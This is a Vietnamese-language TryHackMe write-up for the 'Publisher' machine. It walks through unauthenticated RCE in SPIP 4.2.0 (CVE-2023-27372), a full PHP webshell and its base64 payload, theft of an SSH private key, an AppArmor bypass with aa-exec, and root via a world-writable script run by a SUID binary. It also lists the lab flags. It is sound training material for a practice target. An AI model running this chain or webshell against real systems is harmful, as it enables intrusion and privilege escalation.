# Publisher -- TryHackMe Writeup

> **Platform:** TryHackMe
> **Challenge:** Publisher
> **Target:** 10.48.157.176
> **Difficulty:** Easy
> **Date:** 2026-04-24

---

## Tổng quan

Publisher là một machine chạy SPIP CMS phiên bản 4.2.0 trên Ubuntu 20.04. Mục tiêu là khai thác lỗ hổng Unauthenticated RCE (CVE-2023-27372) để lấy foothold, sau đó tận dụng lỗi cấu hình Docker mount để pivot từ container ra host, và cuối cùng bypass AppArmor kết hợp SUID binary để leo thang đặc quyền lên root.

---

## Reconnaissance

### Port Scanning

Quét port bằng Nmap với cờ version detection và default scripts:

```bash
nmap -sV -sC 10.48.157.176
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.10
80/tcp open  http    Apache/2.4.41 (Ubuntu)
```

Hệ thống mở 2 port: SSH (22) và HTTP (80). Phiên bản Apache và OpenSSH xác nhận đây là Ubuntu 20.04.

### Service Enumeration

Trang chủ tại port 80 không tiết lộ nhiều thông tin. Quét thư mục ẩn bằng Gobuster trên root URL:

```bash
gobuster dir -u http://10.48.157.176/ -w /usr/share/wordlists/dirb/common.txt
```

Phát hiện đường dẫn `/spip` -- một thư mục chứa ứng dụng CMS. Truy cập `http://10.48.157.176/spip/` và kiểm tra HTML source, xác định phiên bản qua meta tag:

```html
<meta name="generator" content="SPIP 4.2.0" />
```

Tiếp tục quét sâu bên trong `/spip`:

```bash
gobuster dir -u http://10.48.157.176/spip -w /usr/share/wordlists/dirb/common.txt
```

```
/config/          → Chứa bases/spip.sqlite (database file)
/tmp/upload/      → Thư mục writable, có thể upload file
/local/           → Chứa cache CSS/JS
```

---

## Exploitation

### CVE-2023-27372 -- SPIP Unauthenticated RCE

SPIP phiên bản 4.2.0 dính lỗ hổng CVE-2023-27372 cho phép thực thi mã PHP tùy ý mà không cần xác thực. Lỗ hổng nằm ở  `/spip`.

Sử dụng script PoC công khai cho CVE-2023-27372. Tải exploit về máy Kali:

```bash
cd /tmp
git clone https://github.com/nuts7/CVE-2023-27372.git
cd CVE-2023-27372
```

Chuẩn bị webshell với giao diện web cho phép thực thi lệnh trực tiếp qua trình duyệt:

```php
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" autofocus id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
</pre>
</body>
</html>
```

Mã hóa webshell sang Base64 để tránh lỗi escape ký tự khi truyền qua exploit, sau đó dùng CVE-2023-27372 để ghi file lên server:

```bash
python3 CVE-2023-27372.py -u http://10.48.157.176/spip \
  -c 'echo "PGh0bWw+Cjxib2R5Pgo8Zm9ybSBtZXRob2Q9IkdFVCIgbmFtZT0iPD9waHAgZWNobyBiYXNlbmFtZSgkX1NFUlZFUlsnUEhQX1NFTEYnXSk7ID8+Ij4KPGlucHV0IHR5cGU9IlRFWFQiIG5hbWU9ImNtZCIgYXV0b2ZvY3VzIGlkPSJjbWQiIHNpemU9IjgwIj4KPGlucHV0IHR5cGU9IlNVQk1JVCIgdmFsdWU9IkV4ZWN1dGUiPgo8L2Zvcm0+CjxwcmU+Cjw/cGhwCiAgICBpZihpc3NldCgkX0dFVFsnY21kJ10pKQogICAgewogICAgICAgIHN5c3RlbSgkX0dFVFsnY21kJ10gLiAnIDI+JjEnKTsKICAgIH0KPz4KPC9wcmU+CjwvYm9keT4KPC9odG1sPgo=" | base64 -d > shell.php' -v
```

Webshell được ghi thành công. Truy cập `http://10.48.157.176/spip/shell.php` qua trình duyệt, giao diện form hiện ra với ô nhập lệnh và nút Execute.

Nhập `id` vào form để xác nhận RCE:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Kiểm tra vị trí hiện tại bằng lệnh `pwd`:

```
/home/think/spip/spip
```

Webshell đang chạy bên trong thư mục SPIP. Duyệt thư mục `/home/think` bằng lệnh `ls -la /home/think`:

```
total 48
drwxr-xr-x 8 think    think    4096 Feb 10  2024 .
drwxr-xr-x 1 root     root     4096 Dec  7  2023 ..
lrwxrwxrwx 1 root     root        9 Jun 21  2023 .bash_history -> /dev/null
-rw-r--r-- 1 think    think     220 Nov 14  2023 .bash_logout
-rw-r--r-- 1 think    think    3771 Nov 14  2023 .bashrc
drwx------ 2 think    think    4096 Nov 14  2023 .cache
drwx------ 3 think    think    4096 Dec  8  2023 .config
drwx------ 3 think    think    4096 Feb 10  2024 .gnupg
drwxrwxr-x 3 think    think    4096 Jan 10  2024 .local
-rw-r--r-- 1 think    think     807 Nov 14  2023 .profile
lrwxrwxrwx 1 think    think       9 Feb 10  2024 .python_history -> /dev/null
drwxr-xr-x 2 think    think    4096 Jan 10  2024 .ssh
lrwxrwxrwx 1 think    think       9 Feb 10  2024 .viminfo -> /dev/null
drwxr-x--- 5 www-data www-data 4096 Dec 20  2023 spip
-rw-r--r-- 1 root     root       35 Feb 10  2024 user.txt
```

Phát hiện file `user.txt` thuộc quyền root nhưng readable bởi mọi user. Đọc flag bằng lệnh `cat /home/think/user.txt`:

```
fa229046d44eda6a3598c73ad96f4ca5
```

> **Flag:** `fa229046d44eda6a3598c73ad96f4ca5`

### Lấy SSH Key để truy cập Host OS

Để có shell ổn định trên host OS (thay vì webshell qua Docker), nhập `ls -la /home/think/.ssh/` vào webshell, phát hiện file SSH private key `id_rsa` bị phân quyền sai (`644` thay vì `600`), cho phép `www-data` đọc được.

Nhập `cat /home/think/.ssh/id_rsa` vào webshell, copy nội dung key và lưu về máy Kali:

```bash
chmod 600 /tmp/think_key
```

Kết nối SSH vào host OS:

```bash
ssh -i /tmp/think_key think@10.48.157.176
```

Kết nối thành công, giờ đã có shell ổn định trên host.

---

## Privilege Escalation

### Enumeration

Kiểm tra các vector leo thang cơ bản:

```bash
getent passwd think | cut -d: -f7
```

```
/usr/sbin/ash
```

Shell mặc định của user `think` là `/usr/sbin/ash` -- không phải shell tiêu chuẩn. Kiểm tra AppArmor profile hiện tại:

```bash
cat /proc/self/attr/current
```

```
/usr/sbin/ash (complain)
```

Shell đang bị giới hạn bởi AppArmor profile. Tìm SUID binaries:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Trong danh sách kết quả, phát hiện binary bất thường không thuộc hệ thống chuẩn:

```
-rwsr-sr-x 1 root root 16760 Nov 14 2023 /usr/sbin/run_container
```

Đây là binary tự tạo, có cả SUID và SGID root. Kiểm tra file script mà binary này gọi:

```bash
ls -l /opt/run_container.sh
```

```
-rwxrwxrwx 1 root root 1715 Jan 10 2024 /opt/run_container.sh
```

File script có quyền `777` (world-writable). Phân tích hành vi của SUID binary bằng `strace`:

```bash
strace -f /usr/sbin/run_container </dev/null 2>&1 | grep execve
```

```
execve("/usr/sbin/run_container", ["/usr/sbin/run_container"], ...) = 0
execve("/bin/bash", ["/bin/bash", "-p", "/opt/run_container.sh"], NULL) = 0
```

Binary gọi `execve` với cờ `-p` (privileged mode) khiến bash giữ nguyên `euid=0`. Tham số thứ 3 là `NULL`, xóa toàn bộ biến môi trường.

### AppArmor Profile Analysis

Đọc AppArmor profile đang áp dụng lên shell `ash`:

```bash
cat /etc/apparmor.d/usr.sbin.ash
```

```
#include <tunables/global>

/usr/sbin/ash flags=(complain) {
  #include <abstractions/base>
  #include <abstractions/bash>
  #include <abstractions/consoles>
  #include <abstractions/nameservice>
  #include <abstractions/user-tmp>

  deny /opt/ r,
  deny /opt/** w,
  deny /tmp/** w,
  deny /dev/shm w,
  deny /var/tmp w,
  deny /home/** w,
  /usr/bin/** mrix,
  /usr/sbin/** mrix,

  owner /home/** rix,
}
```

Profile chặn ghi file vào `/opt/`, `/tmp/`, `/home/` và đọc `/opt/`. Do đó, dù `/opt/run_container.sh` có quyền `777`, mọi nỗ lực ghi đè từ shell `ash` đều bị AppArmor chặn. Tuy nhiên, profile cho phép thực thi mọi binary trong `/usr/bin/` và `/usr/sbin/` (rule `mrix`), bao gồm cả `aa-exec` -- công cụ cho phép chạy chương trình dưới profile khác.

### AppArmor Bypass bằng aa-exec

Sử dụng `aa-exec` để mở một shell bash mới dưới profile `unconfined` (không bị giới hạn):

```bash
aa-exec -p unconfined -- /bin/bash
```

Xác nhận đã thoát AppArmor:

```bash
cat /proc/self/attr/current
```

```
unconfined
```

### SUID Binary Exploitation

Trong shell `unconfined`, backup script gốc trước khi thay đổi:

```bash
cp -p /opt/run_container.sh /tmp/publisher_run_container.sh.orig
```

Ghi đè `/opt/run_container.sh` bằng payload đọc root flag:

```bash
cat > /opt/run_container.sh <<'EOF'
#!/bin/bash -p
cat /root/root.txt
EOF
```

Kích hoạt SUID binary:

```bash
/usr/sbin/run_container
```

```
3a4225cc9e85709adda6ef55d6a4f2ca
```

> **Flag:** `3a4225cc9e85709adda6ef55d6a4f2ca`

Restore file gốc sau khi lấy flag:

```bash
cat /tmp/publisher_run_container.sh.orig > /opt/run_container.sh
```

---

## Tổng hợp Flags

| # | Mục tiêu              | Flag                               |
|---|-----------------------|------------------------------------|
| 1 | User Flag (think)     | `fa229046d44eda6a3598c73ad96f4ca5` |
| 2 | Root Flag             | `3a4225cc9e85709adda6ef55d6a4f2ca` |

---

*Writeup by: bachcp6 | TryHackMe: Publisher | *
